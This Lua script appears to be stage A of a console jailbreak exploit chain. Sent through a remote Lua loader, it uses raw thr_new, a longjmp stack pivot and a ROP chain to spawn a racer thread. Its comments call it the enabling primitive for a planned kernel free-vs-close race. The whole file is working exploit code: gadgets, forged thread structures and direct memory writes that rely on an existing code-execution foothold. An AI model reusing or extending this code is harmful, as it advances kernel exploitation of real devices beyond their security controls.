-- BT FIRE — STAGE A: racer-thread sanity. Spawn a bare-syscall ROP thread via raw thr_new
-- (prim_thread: start fn = libc longjmp into a jmpbuf that pivots rsp to a ropchain). The racer
-- spins on a start-signal cell, then stores a magic + its own pid to shared cells and exits. Main
-- flips the start-signal and polls. Proves we can run a concurrent racer unjailbroken (the enabling
-- primitive for the bt free-vs-close race). NO kernel bug touched here.
-- Run: python3 ../remote_lua_loader/payloads/send_lua.py 192.168.48.93 9026 btfire_a.lua
syscall.resolve({ getpid = 20, thr_new = 0x1c7, thr_exit = 0x1af, sched_yield = 331, nanosleep = 240 })

local function num(x) if type(x)=="number" then return x end return x:tonumber() end

-- inline prim_thread (raw thr_new + longjmp->stack-pivot into a ropchain); uses global
-- fcall/libc_addrofs/gadgets/memory/ropchain
local prim_thread = {}
prim_thread.__index = prim_thread
function prim_thread.init()
  local setjmp = fcall(libc_addrofs.setjmp)
  local jmpbuf = memory.alloc(0x60)
  setjmp(jmpbuf)
  prim_thread.fpu_ctrl_value = memory.read_dword(jmpbuf + 0x40)
  prim_thread.mxcsr_value = memory.read_dword(jmpbuf + 0x44)
  prim_thread.initialized = true
end
function prim_thread:prepare_structure()
  local jmpbuf = memory.alloc(0x60)
  memory.write_qword(jmpbuf, gadgets["ret"])
  memory.write_qword(jmpbuf + 0x10, self.chain.stack_base)
  memory.write_dword(jmpbuf + 0x40, prim_thread.fpu_ctrl_value)
  memory.write_dword(jmpbuf + 0x44, prim_thread.mxcsr_value)
  local stack_size, tls_size = 0x400, 0x40
  self.thr_new_args = memory.alloc(0x80)
  self.tid_addr = memory.alloc(0x8)
  local cpid = memory.alloc(0x8)
  local stack = memory.alloc(stack_size)
  local tls = memory.alloc(tls_size)
  memory.write_qword(self.thr_new_args, libc_addrofs.longjmp)
  memory.write_qword(self.thr_new_args + 0x8, jmpbuf)
  memory.write_qword(self.thr_new_args + 0x10, stack)
  memory.write_qword(self.thr_new_args + 0x18, stack_size)
  memory.write_qword(self.thr_new_args + 0x20, tls)
  memory.write_qword(self.thr_new_args + 0x28, tls_size)
  memory.write_qword(self.thr_new_args + 0x30, self.tid_addr)
  memory.write_qword(self.thr_new_args + 0x38, cpid)
  self.ready = true
end
function prim_thread:new(chain)
  if not prim_thread.initialized then prim_thread.init() end
  if not chain.stack_base then error("chain must be a ropchain") end
  chain:push_syscall(syscall.thr_exit, 0)
  local self = setmetatable({}, prim_thread); self.chain = chain; return self
end
function prim_thread:run()
  if not self.ready then self:prepare_structure() end
  if num(syscall.thr_new(self.thr_new_args, 0x68)) == -1 then
    error("thr_new error: " .. tostring(get_error_string and get_error_string() or "?"))
  end
  self.ready = false
  self.tid = num(memory.read_qword(self.tid_addr))
  return self.tid
end

local function rop_wait_for(chain, addr, op, val)
  chain:gen_loop(addr, op, val, function() chain:push_syscall(syscall.sched_yield) end)
end

function main()
  print("[A] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))

  local start_signal = memory.alloc(0x8); memory.write_qword(start_signal, 0)
  local heartbeat    = memory.alloc(0x8); memory.write_qword(heartbeat, 0)
  local tidcell      = memory.alloc(0x8); memory.write_qword(tidcell, 0)

  local chain = ropchain()
  rop_wait_for(chain, start_signal, "==", 0)   -- spin until main sets start_signal != 0
  chain:push_set_rax(0x1337beef)
  chain:push_store_rax_into_memory(heartbeat)  -- heartbeat = 0x1337beef
  chain:push_syscall(syscall.getpid)
  chain:push_store_rax_into_memory(tidcell)    -- tidcell = getpid() (same proc as main)

  local thr = prim_thread:new(chain)
  local tid = thr:run()
  print(string.format("[A] racer spawned tid=%d (start_signal still 0, racer spinning)", tid))

  -- let it spin a bit, confirm it has NOT written yet
  local ts = memory.alloc(0x10); memory.write_qword(ts,0); memory.write_qword(ts+8, 50000000) -- 50ms
  syscall.nanosleep(ts, 0)
  print(string.format("[A] before go: heartbeat=0x%x (expect 0)", num(memory.read_qword(heartbeat))))

  -- release the racer
  memory.write_qword(start_signal, 1)

  local ok = false
  for i = 1, 40 do
    syscall.nanosleep(ts, 0)
    if num(memory.read_qword(heartbeat)) == 0x1337beef then ok = true; break end
  end
  print(string.format("[A] after go:  heartbeat=0x%x  tidcell=%d  racer_ran=%s",
    num(memory.read_qword(heartbeat)), num(memory.read_qword(tidcell)), tostring(ok)))
  print("[A] done — " .. (ok and "RACER WORKS (concurrent ROP thread confirmed)" or "racer did NOT run"))
end
main()
